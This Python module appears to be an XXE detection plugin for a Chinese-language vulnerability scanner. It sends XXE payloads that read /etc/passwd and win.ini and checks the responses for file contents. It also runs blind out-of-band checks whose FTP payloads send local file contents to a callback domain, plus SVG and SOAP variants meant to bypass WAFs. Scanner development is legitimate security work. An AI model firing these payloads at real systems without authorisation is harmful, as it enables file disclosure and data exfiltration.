"""XXE XML外部实体注入检测POC"""

from modules.poc.base import BasePOC
from utils.logger import ScanResult
from core.config import SEVERITY_HIGH


class XXEPOC(BasePOC):
    tags = ["xxe"]
    name = "XML外部实体注入(XXE)"
    severity = SEVERITY_HIGH
    category = "注入漏洞"

    # 常见XML接口路径
    XML_PATHS = [
        "api/xml", "xml", "soap", "ws", "webservice",
        "xmlrpc", "api", "service", "xml.php",
        "api/v1/xml", "rest/xml", "feed",
    ]

    # Linux XXE payload
    XXE_PAYLOAD_LINUX = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
        '<foo>&xxe;</foo>'
    )

    # Windows XXE payload
    XXE_PAYLOAD_WIN = (
        '<?xml version="1.0" encoding="UTF-8"?>'
        '<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">]>'
        '<foo>&xxe;</foo>'
    )

    # 检测特征（文件内容泄露）
    LINUX_INDICATORS = ["root:", "/bin/bash", "/bin/sh", "daemon:", "nobody:"]
    WIN_INDICATORS = ["[fonts]", "[extensions]", "[files]", "for 16-bit app support"]

    # 经典错误回显检测（部分解析器会直接输出ENTITY内容）
    ERROR_INDICATORS = [
        " failed", "error", "Invalid", "XML", "parse", "exception",
        "IO", "read error", "Entity", "network", "systemId",
    ]

    async def _test_url(self, url: str, payload: str, indicators: list, desc: str) -> bool:
        """向指定URL发送XXE payload，返回是否命中"""
        resp = await self.http.post(
            url,
            data=payload,
            headers={"Content-Type": "application/xml"},
        )
        if not resp:
            return False
        text = resp.get("text", "")

        for ind in indicators:
            if ind.lower() in text.lower():
                self.logger.add_result(ScanResult(
                    module="漏洞扫描", name=self.name, severity=self.severity,
                    target=url,
                    detail=f"XML接口 {desc} 存在XXE漏洞",
                    evidence=f"Payload发送了外部实体引用，响应包含文件内容: {ind}",
                    solution="禁用XML外部实体(XXE)，升级到不易受攻击的XML解析库，使用安全配置"
                ))
                return True
        return False

    async def check(self):
        # 1) 探测常见XML路径
        for path in self.XML_PATHS:
            url = self._build_url(path)

            # 试Linux payload
            if await self._test_url(url, self.XXE_PAYLOAD_LINUX,
                                     self.LINUX_INDICATORS, f"{path}(Linux)"):
                return True
            # 试Windows payload
            if await self._test_url(url, self.XXE_PAYLOAD_WIN,
                                     self.WIN_INDICATORS, f"{path}(Windows)"):
                return True

        # 2) 探测根URL（有些服务根路径即接受XML）
        payloads = [
            (self.XXE_PAYLOAD_LINUX, self.LINUX_INDICATORS, "root(linux)"),
            (self.XXE_PAYLOAD_WIN, self.WIN_INDICATORS, "root(windows)"),
        ]
        for payload, indicators, desc in payloads:
            resp = await self.http.post(
                self.target.url,
                data=payload,
                headers={"Content-Type": "application/xml"},
            )
            if not resp:
                continue
            text = resp.get("text", "")
            for ind in indicators:
                if ind.lower() in text.lower():
                    self.logger.add_result(ScanResult(
                        module="漏洞扫描", name=self.name, severity=self.severity,
                        target=self.target.url,
                        detail=f"根路径XML接口存在XXE漏洞",
                        evidence=f"Payload发送了外部实体引用，响应包含文件内容: {ind}",
                        solution="禁用XML外部实体(XXE)，升级到不易受攻击的XML解析库，使用安全配置"
                    ))
                    return True

        # ========== OOB 盲 XXE 检测（HTTP + DNS + FTP 三条通道） ==========
        if self.http.oob:
            return await self._check_oob()

        return None

    async def _check_oob(self):
        """使用 OOB 反连平台检测盲 XXE（HTTP/DNS/FTP 多通道尝试）"""
        oob = self.http.oob
        test_targets = [self.target.url] + [self._build_url(p) for p in self.XML_PATHS]

        # ─── 通道1: HTTP OOB ───
        http_token = oob.generate_token(prefix="xxe_http")
        await oob.register(http_token, ttl=120)
        http_url = oob.get_http_url(http_token)
        self.logger.log(f"[XXE] HTTP OOB: token={http_token}")

        await self._send_xxe_payloads(test_targets, http_url)

        http_entry = await oob.poll(http_token, timeout=15, interval=1.5)
        if http_entry and http_entry.hit_count > 0:
            return self._report_oob(http_entry, "HTTP OOB", http_token)

        # ─── 通道2: DNS OOB（更易穿透防火墙，部分解析器只解析域名） ───
        dns_token = oob.generate_token(prefix="xxe_dns")
        await oob.register(dns_token, ttl=120)
        dns_domain = oob.get_dns_domain(dns_token)
        self.logger.log(f"[XXE] DNS OOB: domain={dns_domain}")

        dns_payloads = [
            # DNS 域名引用
            (
                f'<?xml version="1.0" encoding="UTF-8"?>'
                f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://{dns_domain}/a">]>'
                f'<foo>&xxe;</foo>'
            ),
            # 参数实体 + DNS（更隐蔽）
            (
                f'<?xml version="1.0" encoding="UTF-8"?>'
                f'<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://{dns_domain}/b"> %xxe;]>'
                f'<foo>test</foo>'
            ),
            # 纯 DNS 引用（无需 HTTP）
            (
                f'<?xml version="1.0" encoding="UTF-8"?>'
                f'<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "dns://{dns_domain}/c"> %xxe;]>'
                f'<foo>test</foo>'
            ),
        ]

        for url in test_targets:
            for payload in dns_payloads:
                try:
                    await self.http.post(
                        url, data=payload,
                        headers={"Content-Type": "application/xml"},
                    )
                except Exception:
                    pass

        dns_entry = await oob.poll(dns_token, timeout=15, interval=1.5)
        if dns_entry and dns_entry.hit_count > 0:
            return self._report_oob(dns_entry, "DNS OOB", dns_token)

        # ─── 通道3: FTP OOB（经典盲XXE数据外带协议） ───
        ftp_token = oob.generate_token(prefix="xxe_ftp")
        await oob.register(ftp_token, ttl=120)
        ftp_domain = oob.get_dns_domain(ftp_token)
        self.logger.log(f"[XXE] FTP OOB: domain={ftp_domain}")

        # FTP 外带数据 payload（利用参数实体 + 外部 DTD）
        # 通过 HTTP 加载外部 DTD，DTD 中通过 FTP 发送文件内容
        ftp_payloads = [
            # 经典 FTP 外带：尝试读取 /etc/hostname 并通过 FTP 发送
            (
                f'<?xml version="1.0" encoding="UTF-8"?>'
                f'<!DOCTYPE foo ['
                f'<!ENTITY % xxe SYSTEM "file:///etc/hostname">'
                f'<!ENTITY % call SYSTEM "ftp://{ftp_domain}/%xxe;">'
                f'%call;'
                f']>'
                f'<foo>test</foo>'
            ),
            # FTP 外带 /etc/passwd 片段
            (
                f'<?xml version="1.0" encoding="UTF-8"?>'
                f'<!DOCTYPE foo ['
                f'<!ENTITY % xxe SYSTEM "file:///etc/passwd">'
                f'<!ENTITY % call SYSTEM "ftp://{ftp_domain}/%xxe;">'
                f'%call;'
                f']>'
                f'<foo>test</foo>'
            ),
            # FTP 外带 WIN.INI（Windows）
            (
                f'<?xml version="1.0" encoding="UTF-8"?>'
                f'<!DOCTYPE foo ['
                f'<!ENTITY % xxe SYSTEM "file:///C:/Windows/win.ini">'
                f'<!ENTITY % call SYSTEM "ftp://{ftp_domain}/%xxe;">'
                f'%call;'
                f']>'
                f'<foo>test</foo>'
            ),
        ]

        for url in test_targets:
            for payload in ftp_payloads:
                try:
                    await self.http.post(
                        url, data=payload,
                        headers={"Content-Type": "application/xml"},
                    )
                except Exception:
                    pass

        ftp_entry = await oob.poll(ftp_token, timeout=15, interval=1.5)
        if ftp_entry and ftp_entry.hit_count > 0:
            return self._report_oob(ftp_entry, "FTP OOB（含文件外带）", ftp_token)

        self.logger.log("[XXE] 所有 OOB 通道均未收到回调（盲 XXE 未触发）")
        return None

    async def _send_xxe_payloads(self, targets: list, callback_url: str):
        """发送 HTTP OOB XXE payload"""
        # 通用实体引用
        xxe_oob_payload = (
            f'<?xml version="1.0" encoding="UTF-8"?>'
            f'<!DOCTYPE foo [<!ENTITY xxe SYSTEM "{callback_url}">]>'
            f'<foo>&xxe;</foo>'
        )
        # 参数实体
        xxe_pe_payload = (
            f'<?xml version="1.0" encoding="UTF-8"?>'
            f'<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "{callback_url}"> %xxe;]>'
            f'<foo>test</foo>'
        )
        # SVG 内嵌 XXE（绕过部分 WAF）
        svg_xxe = (
            f'<?xml version="1.0" encoding="UTF-8"?>'
            f'<!DOCTYPE svg [<!ENTITY xxe SYSTEM "{callback_url}">]>'
            f'<svg xmlns="http://www.w3.org/2000/svg">&xxe;</svg>'
        )
        # SOAP 格式
        soap_xxe = (
            f'<?xml version="1.0" encoding="UTF-8"?>'
            f'<!DOCTYPE soap [<!ENTITY xxe SYSTEM "{callback_url}">]>'
            f'<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">'
            f'<soap:Body><test>&xxe;</test></soap:Body></soap:Envelope>'
        )

        for url in targets:
            for payload in (xxe_oob_payload, xxe_pe_payload, svg_xxe, soap_xxe):
                content_types = ["application/xml", "text/xml", "application/soap+xml"]
                for ct in content_types:
                    try:
                        await self.http.post(url, data=payload, headers={"Content-Type": ct})
                    except Exception:
                        pass

    def _report_oob(self, entry, channel: str, token: str):
        """生成 OOB XXE 检测报告"""
        records = entry.records
        sources = ", ".join(set(r.source_ip for r in records))
        protocols = ", ".join(set(r.protocol for r in records))
        # 检查是否有数据外带
        data_samples = []
        for r in records:
            if r.data:
                data_samples.append(r.data[:200])

        extra_info = ""
        if data_samples:
            extra_info = f"\n外带数据样本: {' | '.join(data_samples[:3])}"

        self.logger.add_result(ScanResult(
            module="漏洞扫描",
            name=f"{self.name}({channel}盲检测)",
            severity=self.severity,
            target=self.target.url,
            detail=f"目标存在盲 XXE 漏洞（{channel} 反连确认）",
            evidence=(
                f"OOB 收到来自 {sources} 的回调（协议: {protocols}），"
                f"命中 {entry.hit_count} 次。Token: {token}{extra_info}\n"
                f"说明目标 XML 解析器处理了外部实体引用并发起外部请求。"
            ),
            solution=(
                "禁用XML外部实体(XXE)，升级到不易受攻击的XML解析库，"
                "使用安全配置；禁用 DTD 处理"
            ),
        ))
        return True